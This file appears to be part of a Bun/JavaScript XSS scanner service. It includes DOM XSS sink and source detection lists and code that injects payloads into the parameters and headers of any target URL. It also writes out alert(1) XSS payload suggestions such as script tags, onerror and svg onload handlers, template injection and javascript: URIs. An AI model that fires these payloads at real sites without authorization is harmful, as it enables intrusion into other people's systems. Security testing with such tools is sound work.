      pattern: "new Function(",
      type: "dom",
      description: "new Function() constructor",
      severity: "critical",
      sources: ["any user input"],
      mitigation: "Never create Function from user input"
    },
    {
      pattern: "$.html(",
      type: "jquery",
      description: "jQuery html() - sets innerHTML",
      severity: "critical",
      sources: ["location.hash", "location.search", "AJAX responses", "user input"],
      mitigation: "Use $.text() instead of $.html(), or sanitize with DOMPurify"
    },
    {
      pattern: "$.append(",
      type: "jquery",
      description: "jQuery append() - adds HTML to element",
      severity: "critical",
      sources: ["location.hash", "location.search", "AJAX responses", "user input"],
      mitigation: "Use $.text() or DOM creation methods instead"
    },
    {
      pattern: "$.prepend(",
      type: "jquery",
      description: "jQuery prepend() - adds HTML to beginning",
      severity: "critical",
      sources: ["location.hash", "user input"],
      mitigation: "Use $.text() or DOM creation methods instead"
    },
    {
      pattern: "$.after(",
      type: "jquery",
      description: "jQuery after() - inserts HTML after element",
      severity: "high",
      sources: ["user input"],
      mitigation: "Use DOM insertion methods instead"
    },
    {
      pattern: "$.before(",
      type: "jquery",
      description: "jQuery before() - inserts HTML before element",
      severity: "high",
      sources: ["user input"],
      mitigation: "Use DOM insertion methods instead"
    },
    {
      pattern: "$.replaceWith(",
      type: "jquery",
      description: "jQuery replaceWith() - replaces element with HTML",
      severity: "critical",
      sources: ["user input"],
      mitigation: "Use DOM manipulation methods instead"
    },
    {
      pattern: ".append(",
      type: "jquery",
      description: "Native Element.append() - can add HTML strings",
      severity: "high",
      sources: ["user input"],
      mitigation: "Use createElement and appendChild instead"
    },
    {
      pattern: "location.href",
      type: "dom",
      description: "location.href assignment - can cause navigation XSS",
      severity: "high",
      sources: ["user input"],
      mitigation: "Validate URLs before assignment, use allowlists"
    },
    {
      pattern: "location.replace(",
      type: "dom",
      description: "location.replace() - replaces current page",
      severity: "high",
      sources: ["user input"],
      mitigation: "Validate URLs before using"
    },
    {
      pattern: "location.assign(",
      type: "dom",
      description: "location.assign() - navigates to URL",
      severity: "high",
      sources: ["user input"],
      mitigation: "Validate URLs before using"
    },
    {
      pattern: "location.pathname",
      type: "dom",
      description: "location.pathname modification",
      severity: "medium",
      sources: ["user input"],
      mitigation: "Validate path components"
    },
    {
      pattern: "jQuery(",
      type: "jquery",
      description: "jQuery selector with user input",
      severity: "medium",
      sources: ["location.hash", "user input"],
      mitigation: "Validate/escape selectors, use .find() with fixed selectors"
    },
    {
      pattern: "$(",
      type: "jquery",
      description: "jQuery $() shorthand with user input",
      severity: "medium",
      sources: ["location.hash", "user input"],
      mitigation: "Validate/escape selectors"
    },
    {
      pattern: "script.src",
      type: "dom",
      description: "Dynamic script src assignment",
      severity: "critical",
      sources: ["user input", "URL parameters"],
      mitigation: "Allowlist script sources, use CSP"
    },
    {
      pattern: "Object.assign(",
      type: "dom",
      description: "Object.assign with prototype pollution potential",
      severity: "high",
      sources: ["JSON input, user input"],
      mitigation: "Use frozen/null-prototype objects, validate structure"
    },
    {
      pattern: "__proto__",
      type: "dom",
      description: "Prototype pollution vector",
      severity: "critical",
      sources: ["JSON input, query parameters, URL hash"],
      mitigation: "Use Object.freeze, validate JSON schema"
    },
    {
      pattern: "constructor.prototype",
      type: "dom",
      description: "Constructor prototype pollution",
      severity: "critical",
      sources: ["JSON input, deep merge operations"],
      mitigation: "Use safe merge utilities, validate inputs"
    },
    {
      pattern: "{{",
      type: "template",
      description: "Angular/template expression syntax",
      severity: "high",
      sources: ["user input rendered in Angular app"],
      mitigation: "Update Angular, use strict contextual escaping"
    },
    {
      pattern: "${",
      type: "template",
      description: "ES6 template literal expression",
      severity: "high",
      sources: ["user input interpolated into templates"],
      mitigation: "Never interpolate user input in template literals"
    },
    {
      pattern: "<%=",
      type: "template",
      description: "Server-side template expression (ERB/EJS style)",
      severity: "critical",
      sources: ["user input in server templates"],
      mitigation: "Use output encoding, update template engine"
    },
    {
      pattern: "#{",
      type: "template",
      description: "Ruby/Vue template expression",
      severity: "high",
      sources: ["user input in templates"],
      mitigation: "Use proper escaping functions"
    }
  ];
  static DANGEROUS_SOURCES = [
    { pattern: "location.hash", description: "URL fragment identifier" },
    { pattern: "location.search", description: "URL query string" },
    { pattern: "location.href", description: "Full URL" },
    { pattern: "location.pathname", description: "URL path component" },
    { pattern: "document.URL", description: "Full document URL" },
    { pattern: "document.documentURI", description: "Document URI" },
    { pattern: "document.referrer", description: "Referring page URL" },
    { pattern: "document.cookie", description: "Document cookies" },
    { pattern: "document.domain", description: "Document domain" },
    { pattern: "window.name", description: "Window name property" },
    { pattern: "postMessage", description: "Cross-origin message" },
    { pattern: "localStorage", description: "Local storage data" },
    { pattern: "sessionStorage", description: "Session storage data" },
    { pattern: "message.event", description: "Message event data" },
    { pattern: "event.data", description: "Event data property" },
    { pattern: "event.source", description: "Event source" },
    { pattern: "arguments", description: "Function arguments" },
    { pattern: "this", description: "This context (can be controlled)" }
  ];
  analyzeDomXss(responseBody) {
    const results = {};
    const scripts = this.extractScripts(responseBody);
    const foundSources = [];
    const foundSinks = [];
    const dataFlowPaths = [];
    for (const script of scripts) {
      for (const source of DomXssDetector.DANGEROUS_SOURCES) {
        if (script.code.includes(source.pattern)) {
          if (!foundSources.includes(source.pattern)) {
            foundSources.push(source.pattern);
            results.sourcePattern = source.pattern;
          }
        }
      }
      for (const sink of DomXssDetector.DANGEROUS_SINKS) {
        const sinkRegex = new RegExp(this.escapeRegex(sink.pattern), "gi");
        if (sinkRegex.test(script.code)) {
          if (!foundSinks.includes(sink.pattern)) {
            foundSinks.push(sink.pattern);
            results.sinkPattern = sink.pattern;
            const snippetMatch = script.code.match(new RegExp(`.{0,50}${this.escapeRegex(sink.pattern)}.{0,50}`, "i"));
            if (snippetMatch) {
              results.vulnerableCodeSnippet = snippetMatch[0].trim();
            }
          }
        }
      }
      const flowPath = this.traceDataFlow(script.code);
      if (flowPath && !dataFlowPaths.includes(flowPath)) {
        dataFlowPaths.push(flowPath);
        results.dataFlowPath = flowPath;
      }
    }
    results.jqueryVulnerable = this.checkJqueryVulnerability(responseBody);
    if (foundSources.length > 0 || foundSinks.length > 0) {
      return results;
    }
    return;
  }
  extractScripts(html) {
    const scripts = [];
    const scriptRegex = /<script(?:\s[^>]*)?>([\s\S]*?)<\/script\s*>/gi;
    let match;
    while ((match = scriptRegex.exec(html)) !== null) {
      if (match[1] && match[1].trim()) {
        scripts.push({ type: "inline", code: match[1] });
      }
    }
    const eventHandlerRegex = /(\w+)\s*=\s*"([^"]*(?:alert|prompt|confirm|eval|innerHTML|outerHTML)[^"]*)"/gi;
    while ((match = eventHandlerRegex.exec(html)) !== null) {
      scripts.push({ type: "event-handler", code: `${match[1]} = function() { ${match[2]} }` });
    }
    const jsUriRegex = /javascript:([\s\S]*?)(?=["'\s>])/gi;
    while ((match = jsUriRegex.exec(html)) !== null) {
      scripts.push({ type: "javascript-uri", code: match[1] });
    }
    return scripts;
  }
  traceDataFlow(code) {
    const variableAssignments = new Map;
    const sourcePatterns = DomXssDetector.DANGEROUS_SOURCES.map((s) => s.pattern);
    const assignmentRegex = /(?:var|let|const)\s+(\w+)\s*=\s*(\w+(?:\.\w+)*)/g;
    let match;
    while ((match = assignmentRegex.exec(code)) !== null) {
      const varName = match[1];
      const value = match[2];
      if (sourcePatterns.includes(value) || value.startsWith("location.") || value === "window.name") {
        variableAssignments.set(varName, value);
      }
    }
    for (const [varName, source] of variableAssignments) {
      const sinkPatterns = [".innerHTML", ".outerHTML", ".html(", ".append(", "document.write"];
      for (const sink of sinkPatterns) {
        const usageRegex = new RegExp(`\\w+\\.${sink.replace(/[.(]/g, "\\$&")}\\s*[,)]?\\s*${varName}`, "i");
        const assignRegex = new RegExp(`\\w+\\.${sink.replace(/[.(]/g, "\\$&")}\\s*=\\s*${varName}`, "i");
        if (usageRegex.test(code) || assignRegex.test(code)) {
          return `${source} -> variable:${varName} -> ${sink}`;
        }
      }
    }
    for (const source of sourcePatterns) {
      const directUsageRegex = new RegExp(`[\\w\\]]+\\.(?:innerHTML|outerHTML|html|append)\\s*[,)]?\\s*.*${source.replace(".", "\\.")}`, "i");
      if (directUsageRegex.test(code)) {
        return `${source} -> direct sink usage`;
      }
    }
    return null;
  }
  checkJqueryVulnerability(html) {
    const jqueryVersionMatch = html.match(/jquery[.-]?(\d+\.\d+\.\d+)/i);
    if (jqueryVersionMatch) {
      const version = jqueryVersionMatch[1];
      const [major] = version.split(".").map(Number);
      if (major < 3) {
        return true;
      }
    }
    const dangerousJqueryPatterns = [
      /\$\([^)]*\)\s*\.\s*html\s*\(/i,
      /\$\([^)]*\)\s*\.\s*append\s*\(/i,
      /\$\([^)]*\)\s*\.\s*prepend\s*\(/i,
      /\$\([^)]*\)\s*\.\s*replaceWith\s*\(/i,
      /\$\([^)]*\)\s*\.\s*after\s*\(/i,
      /\$\([^)]*\)\s*\.\s*before\s*\(/i,
      /jQuery\s*\([^)]*\)\s*\.\s*html\s*\(/i,
      /\.load\s*\(\s*['"](?![#\/])/i
    ];
    for (const pattern of dangerousJqueryPatterns) {
      if (pattern.test(html)) {
        const contextMatch = html.match(new RegExp(pattern.source + "[^}]{0,200}", "i"));
        if (contextMatch) {
          const context = contextMatch[0];
          if (/(location|hash|search|getparameter|params|input|value)/i.test(context)) {
            return true;
          }
        }
      }
    }
    return false;
  }
  escapeRegex(str) {
    return str.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
  }
  static getSinks() {
    return [...DomXssDetector.DANGEROUS_SINKS];
  }
  static getSources() {
    return [...DomXssDetector.DANGEROUS_SOURCES];
  }
}

class XSSScanner {
  timeout;
  marker;
  contextAnalyzer;
  confidenceScorer;
  domXssDetector;
  constructor(timeout = 1e4) {
    this.timeout = timeout;
    this.marker = `XSS_${Date.now().toString(36)}_${Math.random().toString(36).substr(2, 8)}`;
    this.contextAnalyzer = new ContextAnalyzer(this.marker);
    this.confidenceScorer = new ConfidenceScorer;
    this.domXssDetector = new DomXssDetector;
  }
  async scan(request) {
    const startTime = Date.now();
    const vulnerabilities = [];
    try {
      const url = new URL(request.target);
      const paramsToTest = this.extractParameters(url, request.params);
      let testedPayloads = 0;
      const contextsTested = new Set;
      for (const param of paramsToTest) {
        const relevantPayloads = this.selectRelevantPayloads(param.name, request.contexts);
        for (const payload of relevantPayloads) {
          testedPayloads++;
          try {
            const result = await this.testParameter(url, param, payload, request);
            if (result) {
              vulnerabilities.push(result);
              result.context.split(",").forEach((c) => contextsTested.add(c.trim()));
              if (result.severity === "critical" && result.confidence > 0.9) {
                break;
              }
            }
          } catch (error) {
            continue;
          }
        }
        const headerResults = await this.testHeaders(url, request);
        vulnerabilities.push(...headerResults);
      }
      return {
        success: true,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities,
        summary: this.calculateSummary(vulnerabilities),
        scannedParameters: paramsToTest.length,
        testedPayloads,
        contextsTested: Array.from(contextsTested)
      };
    } catch (error) {
      return {
        success: false,
        target: request.target,
        timestamp: new Date().toISOString(),
        duration: Date.now() - startTime,
        vulnerabilities: [],
        summary: { totalVulns: 0, critical: 0, high: 0, medium: 0, low: 0, info: 0, byConfidence: this.getEmptyConfidenceBreakdown() },
        scannedParameters: 0,
        testedPayloads: 0,
        contextsTested: [],
        error: error instanceof Error ? error.message : "Unknown error"
      };
    }
  }
  async analyzeContext(request) {
    try {
      const url = new URL(request.target);
      const testPayload = request.payload || "XSS_TEST_MARKER_<script>alert(1)</script>_END";
      const testUrl = new URL(url.toString());
      testUrl.searchParams.set(request.parameter, this.marker + testPayload + this.marker);
      const response = await this.sendRequest(testUrl.toString(), request.method || "GET");
      const contextAnalysis = this.contextAnalyzer.analyzeContext(response.body || "", testPayload);
      const relevantPayloads = COMPLETE_PAYLOADS.filter((p) => p.context.some((c) => c === contextAnalysis.injectionContext || c === "html" || c === "html-body" || c === "polyglot")).slice(0, 20);
      const recommendedTests = this.generateRecommendations(contextAnalysis);
      return {
        success: true,
        target: request.target,
        parameter: request.parameter,
        analysis: contextAnalysis,
        samplePayloads: relevantPayloads,
        recommendedTests,
        timestamp: new Date().toISOString()
      };
    } catch (error) {
      return {
        success: false,
        target: request.target,
        parameter: request.parameter,
        analysis: this.contextAnalyzer.createDefaultAnalysis(),
        samplePayloads: [],
        recommendedTests: [],
        timestamp: new Date().toISOString()
      };
    }
  }
  generateRecommendations(analysis) {
    const recommendations = [];
    switch (analysis.injectionContext) {
      case "html-body":
        recommendations.push("Try script tag payloads: <script>alert(1)</script>");
        recommendations.push("Try image-based payloads: <img src=x onerror=alert(1)>");
        recommendations.push("Try SVG payloads: <svg onload=alert(1)>");
        break;
      case "html-attribute":
        recommendations.push('Try attribute breakout: " onclick="alert(1)');
        recommendations.push("Try template injection if Angular: {{constructor.constructor('alert(1)')()}}");
        break;
      case "javascript-string":
        recommendations.push("Try string breakout: '-alert(1)-'");
        recommendations.push("Try closing script tag first: </script><script>alert(1)</script>");
        break;
      case "comment":
        recommendations.push("Try breaking out of comment: --!><script>alert(1)</script>");
        recommendations.push("This context may not be exploitable");
        break;
      case "style":
        recommendations.push("Try expression() for older IE: expression(alert(1))");
        recommendations.push("Try closing style tag: </style><script>alert(1)</script>");
        break;
      case "url":
        recommendations.push("Try javascript: URI: javascript:alert(1)");
        recommendations.push("Try data URI: data:text/html,<script>alert(1)</script>");
        break;
      default:
        recommendations.push("Try polyglot payload for multiple contexts");
        recommendations.push("Manual testing recommended for unknown contexts");
    }
    if (analysis.sanitizationDetected.detected) {
      recommendations.unshift(`Note: Sanitization detected (${analysis.sanitizationDetected.method}) - try encoding bypass techniques`);
    }
    if (analysis.isExecutablePosition) {
      recommendations.unshift("Payload appears to be in executable position - HIGH LIKELIHOOD of XSS");
    }
    return recommendations;
  }
  extractParameters(url, customParams) {
    const params = [];
    url.searchParams.forEach((value, name) => {
      params.push({ name, value });
    });
    if (customParams) {
      Object.entries(customParams).forEach(([name, value]) => {
        params.push({ name, value });
      });
    }
    return params;
  }
  selectRelevantPayloads(paramName, contexts) {
    let payloads = COMPLETE_PAYLOADS;
    if (contexts && contexts.length > 0) {
      payloads = payloads.filter((p) => p.context.some((c) => contexts.includes(c)));
    }
    payloads.sort((a, b) => {
      const severityOrder = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };
      const aScore = (severityOrder[a.severity] || 5) + (a.requiresInteraction ? 10 : 0);
      const bScore = (severityOrder[b.severity] || 5) + (b.requiresInteraction ? 10 : 0);
      return aScore - bScore;
    });
    return payloads.slice(0, 200);
  }
  async testParameter(url, param, payload, request) {
    const testUrl = new URL(url.toString());
    const injectedValue = this.marker + payload.payload + this.marker;
    testUrl.searchParams.set(param.name, injectedValue);
    const response = await this.sendRequest(testUrl.toString(), request.method || "GET");
    const responseBody = response.body || "";
    if (!responseBody.includes(this.marker)) {
      return null;
    }
    const contextAnalysis = this.contextAnalyzer.analyzeContext(responseBody, payload.payload);
    const domXssDetails = this.domXssDetector.analyzeDomXss(responseBody);
    const domSinkFound = !!domXssDetails;
    const confidenceResult = this.confidenceScorer.calculateConfidence(contextAnalysis, payload.payload, true, domSinkFound, domXssDetails);
    if (confidenceResult.numericScore < 0.1 && !request.verifyContext) {
      return null;
    }
    if ((confidenceResult.level === "NOT_EXECUTABLE" || confidenceResult.level === "FALSE_POSITIVE") && !request.verifyContext) {
      return null;
    }
    const evidence = this.generateEvidence(responseBody, payload.payload, contextAnalysis, confidenceResult);
    return {
      id: `xss-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
      type: "xss",
      subtype: payload.category,
      parameter: param.name,
      payload: payload.payload,
      evidence,
      confidence: confidenceResult.numericScore,
      confidenceLevel: confidenceResult.level,
      confidenceReasons: confidenceResult.reasons,
      severity: payload.severity,
      context: payload.context.join(", "),
      remediation: this.getRemediation(payload.category),
      requestUrl: testUrl.toString(),
      responseSnippet: responseBody.substring(0, 500),
      domBased: payload.category === "dom-based",
      contextAnalysis,
      domXssDetails
    };
  }
  generateEvidence(body, payload, context, confidence) {
    const parts = [];
    parts.push(`[${confidence.level}]`);
    parts.push(`Context: ${context.injectionContext}`);
    if (context.tagNesting.length > 0) {
      parts.push(`Inside tags: ${context.tagNesting.join(" > ")}`);
    }
    if (context.sanitizationDetected.detected) {
      parts.push(`Sanitized (${context.sanitizationDetected.method})`);
    }
    parts.push(confidence.reasons.join("; "));
    if (context.surroundingHTML) {
      const snippet = context.surroundingHTML.substring(0, 200);
      parts.push(`Snippet: ...${snippet}...`);
    }
    return parts.join(" | ");
  }
  async testHeaders(url, request) {
    const vulns = [];
    const headerPayloads = COMPLETE_PAYLOADS.filter((p) => p.category === "script-tag" || p.category === "event-handler").slice(0, 10);
    const headersToTest = [
      { name: "User-Agent", value: "" },
      { name: "Referer", value: url.toString() },
      { name: "X-Forwarded-Host", value: "evil.com" }
    ];
    for (const header of headersToTest) {
      for (const payload of headerPayloads.slice(0, 3)) {
        try {
          const response = await this.sendRequest(url.toString(), "GET", { [header.name]: header.value + payload.payload });
          if ((response.body || "").includes(payload.payload)) {
            const contextAnalysis = this.contextAnalyzer.analyzeContext(response.body || "", payload.payload);
            const confidenceResult = this.confidenceScorer.calculateConfidence(contextAnalysis, payload.payload, true, false);
            vulns.push({
              id: `xss-hdr-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
              type: "xss_header",
              subtype: "header_injection",
              parameter: header.name,
              payload: payload.payload,
              evidence: `Header injection detected: ${header.name}`,
              confidence: confidenceResult.numericScore,
              confidenceLevel: confidenceResult.level,
              confidenceReasons: confidenceResult.reasons,
              severity: "high",
              context: "header",
              remediation: "Encode all header values before use in HTML output.",
              requestUrl: url.toString(),
              responseSnippet: response.body?.substring(0, 500) || "",
              domBased: false,
              contextAnalysis,
              domXssDetails: undefined
            });
          }
        } catch (error) {
          continue;
        }
      }
    }
    return vulns;
  }
  async sendRequest(url, method = "GET", customHeaders) {
    const controller = new AbortController;
    const timeoutId = setTimeout(() => controller.abort(), this.timeout);
    try {
      const headers = {
        Accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 SecurityAudit/1.0",
        ...customHeaders
      };
      const response = await fetch(url, {
        method,
        headers,
        signal: controller.signal,
        redirect: "manual"
      });
      const body = await response.text();
      clearTimeout(timeoutId);
      return { status: response.status, headers: response.headers, body };
    } catch (error) {
      clearTimeout(timeoutId);
      throw error;
    }
  }
  calculateSummary(vulnerabilities) {
    return {
      totalVulns: vulnerabilities.length,
      critical: vulnerabilities.filter((v) => v.severity === "critical").length,
      high: vulnerabilities.filter((v) => v.severity === "high").length,
      medium: vulnerabilities.filter((v) => v.severity === "medium").length,
      low: vulnerabilities.filter((v) => v.severity === "low").length,
      info: vulnerabilities.filter((v) => v.severity === "info").length,
      byConfidence: this.calculateConfidenceBreakdown(vulnerabilities)
    };
  }
  calculateConfidenceBreakdown(vulnerabilities) {
    const breakdown = {
      CONFIRMED_EXECUTABLE: 0,
      LIKELY_EXECUTABLE: 0,
      POSSIBLY_EXECUTABLE: 0,
      SANITIZED_DETECTED: 0,
      NOT_EXECUTABLE: 0,
      FALSE_POSITIVE: 0
    };
    for (const vuln of vulnerabilities) {
      if (vuln.confidenceLevel in breakdown) {
        breakdown[vuln.confidenceLevel]++;
      }
    }
    return breakdown;
  }
  getEmptyConfidenceBreakdown() {
    return {
      CONFIRMED_EXECUTABLE: 0,
      LIKELY_EXECUTABLE: 0,
      POSSIBLY_EXECUTABLE: 0,
      SANITIZED_DETECTED: 0,
      NOT_EXECUTABLE: 0,
      FALSE_POSITIVE: 0
    };
  }
  getRemediation(category) {
    const remediations = {
      "script-tag": "Use output encoding (HTML entity encoding) for all user input displayed in HTML. Implement Content Security Policy (CSP).",
      "event-handler": "Encode user input before including in HTML attributes. Use allowlists for attribute values. Avoid inline event handlers.",
      svg: "Sanitize SVG content. Use a whitelist approach for allowed SVG elements and attributes. Consider using a sanitization library like DOMPurify.",
      "javascript-uri": "Never allow user-controlled data in href, src, or action attributes without validation. Use allowlists for URLs.",
      "data-uri": "Restrict data: URIs in user-controlled content. Validate and sanitize all URL inputs.",
      attribute: "Use proper output encoding for the specific context (HTML attribute encoding). Quote all attribute values.",
      bypass: "Implement defense-in-depth: output encoding, CSP, input validation, and WAF rules. Keep security libraries updated.",
      polyglot: "Context-aware encoding is essential. Determine where user input will be used and apply appropriate encoding.",
      mxss: "Use secure parsing libraries that handle HTML consistently. Test with different browsers and parsers.",
      "csp-bypass": "Review and strengthen CSP policy. Use strict directives. Avoid whitelisting unsafe sources.",
      "dom-based": "Avoid dangerous JavaScript sinks (innerHTML, document.write, etc.). Use safe alternatives like textContent or DOM APIs.",
      encoded: "Decode and validate input before processing. Apply output encoding at the point of rendering.",
      "embedded-content": "Restrict embedded content sources. Use CSP object-src and frame-src directives.",
      generated: "Apply consistent output encoding across all contexts. Implement comprehensive input validation.",
      template: "Update template engine. Use strict contextual escaping. Never concatenate user input into templates."
    };
    return remediations[category] || "Implement proper output encoding based on context. Use Content Security Policy. Validate and sanitize all user inputs.";
  }
  getPayloadStats() {
    const byCategory = {};
    const byContext = {};
    for (const payload of COMPLETE_PAYLOADS) {
      byCategory[payload.category] = (byCategory[payload.category] || 0) + 1;
      for (const ctx of payload.context) {
        byContext[ctx] = (byContext[ctx] || 0) + 1;
      }
    }
    return { total: COMPLETE_PAYLOADS.length, byCategory, byContext };
  }
  getContexts() {
    const contexts = new Set(COMPLETE_PAYLOADS.flatMap((p) => p.context));
    return Array.from(contexts);
  }
  getPayloadsByContext(context, limit = 50, offset = 0) {
    let payloads = COMPLETE_PAYLOADS;
    if (context) {
      payloads = payloads.filter((p) => p.context.includes(context));
    }
    return {
      payloads: payloads.slice(offset, offset + limit),
      total: payloads.length
    };
  }
}
var scanner = new XSSScanner;
console.log("[XSS Scanner] Starting ENHANCED server on port 3041...");
console.log(`[XSS Scanner] Total payloads loaded: ${scanner.getPayloadStats().total}`);
console.log("[XSS Scanner] Features: Context Analysis | Confidence Scoring | DOM XSS Detection");
serve({
  port: 3041,
  fetch(req) {
    const url = new URL(req.url);
    const corsHeaders = {
      "Access-Control-Allow-Origin": "*",
      "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
      "Access-Control-Allow-Headers": "Content-Type, Authorization",
      "Content-Type": "application/json"
    };
    if (req.method === "OPTIONS") {
      return new Response(null, { status: 204, headers: corsHeaders });
    }
    if (url.pathname === "/api/health" || url.pathname === "/health") {
      return Response.json({
        status: "ok",
        service: "xss-scanner",
        version: "2.0.0-enhanced",
        features: [
          "context-analysis",
          "confidence-scoring",
          "dom-xss-detection",
          "sanitization-detection",
          "jquery-pattern-detection"
        ],
        payloadCount: scanner.getPayloadStats().total,
        uptime: process.uptime(),
        timestamp: new Date().toISOString()
      }, { headers: corsHeaders });
    }
    if (url.pathname === "/api/stats") {
      return Response.json({
        success: true,
        data: scanner.getPayloadStats()
      }, { headers: corsHeaders });
    }
    if (url.pathname === "/api/contexts") {
      return Response.json({
        success: true,
        data: scanner.getContexts()
      }, { headers: corsHeaders });
    }
    if (url.pathname === "/api/scan" && req.method === "POST") {
      return req.json().then(async (body) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: "Target URL is required"
          }, { status: 400, headers: corsHeaders });
        }
        console.log(`[XSS Scanner] Starting enhanced scan: ${body.target}`);
        console.log(`[XSS Scanner] Context verification: ${body.verifyContext ? "ENABLED" : "standard"}`);
        const result = await scanner.scan(body);
        console.log(`[XSS Scanner] Scan complete: ${result.vulnerabilities.length} findings`);
        console.log(`[XSS Scanner] Confidence breakdown:`, result.summary.byConfidence);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: "Invalid JSON body"
        }, { status: 400, headers: corsHeaders });
      });
    }
    if (url.pathname === "/api/analyze-context" && req.method === "POST") {
      return req.json().then(async (body) => {
        if (!body.target || !body.parameter) {
          return Response.json({
            success: false,
            error: "Target URL and parameter name are required"
          }, { status: 400, headers: corsHeaders });
        }
        console.log(`[XSS Scanner] Analyzing context: ${body.target}?${body.parameter}=...`);
        const result = await scanner.analyzeContext(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: "Invalid JSON body"
        }, { status: 400, headers: corsHeaders });
      });
    }
    if (url.pathname === "/api/quick-scan" && req.method === "POST") {
      return req.json().then(async (body) => {
        if (!body.target) {
          return Response.json({
            success: false,
            error: "Target URL is required"
          }, { status: 400, headers: corsHeaders });
        }
        body.contexts = ["html", "attribute-value"];
        const result = await scanner.scan(body);
        return Response.json(result, { headers: corsHeaders });
      }).catch(() => {
        return Response.json({
          success: false,
          error: "Invalid JSON body"
        }, { status: 400, headers: corsHeaders });
      });
    }
    if (url.pathname === "/api/payloads") {
      const page = parseInt(url.searchParams.get("page") || "1");
      const limit = parseInt(url.searchParams.get("limit") || "50");
      const category = url.searchParams.get("category");
      const context = url.searchParams.get("context");
      let payloads = COMPLETE_PAYLOADS;
      if (category) {
        payloads = payloads.filter((p) => p.category === category);
      }
      if (context) {
        payloads = payloads.filter((p) => p.context.includes(context));
      }
      const start = (page - 1) * limit;
      return Response.json({
        success: true,
        data: {
          payloads: payloads.slice(start, start + limit),
          pagination: {
            page,
            limit,
            total: payloads.length,
            pages: Math.ceil(payloads.length / limit)
          },
          filters: { category, context }
        }
      }, { headers: corsHeaders });
    }
    if (url.pathname === "/api/sinks") {
      const type = url.searchParams.get("type");
      const sinks = DomXssDetector.getSinks();
      const filteredSinks = type ? sinks.filter((s) => s.type === type) : sinks;
      return Response.json({
        success: true,
        data: {
          sinks: filteredSinks,
          total: filteredSinks.length,
          types: ["dom", "jquery", "template"]
        }
      }, { headers: corsHeaders });
    }
    if (url.pathname === "/api/sources") {
      return Response.json({
        success: true,
        data: {
          sources: DomXssDetector.getSources(),
          total: DomXssDetector.getSources().length
        }
      }, { headers: corsHeaders });
    }
    return Response.json({
      success: false,
      error: "Endpoint not found",
      availableEndpoints: [
        "GET /api/health - Health check with feature list",
        "GET /health - Alias for health check",
        "GET /api/stats - Payload statistics",
        "GET /api/contexts - Available injection contexts",
        "POST /api/scan - Full XSS scan (with verifyContext option)",
        "POST /api/quick-scan - Fast XSS scan",
        "POST /api/analyze-context - Analyze injection context for parameter",
        "GET /api/payloads - List payloads (?context=&category=&page=&limit=)",
        "GET /api/sinks - List DOM XSS sink patterns (?type=)",
        "GET /api/sources - List DOM XSS source patterns"
      ]
    }, { status: 404, headers: corsHeaders });
  }
});
console.log("[XSS Scanner] Enhanced server ready at http://localhost:3041");
console.log("[XSS Scanner] New endpoints: /api/analyze-context, /api/sinks, /api/sources");
console.log("[XSS Scanner] Set verifyContext:true in scan request for detailed analysis");
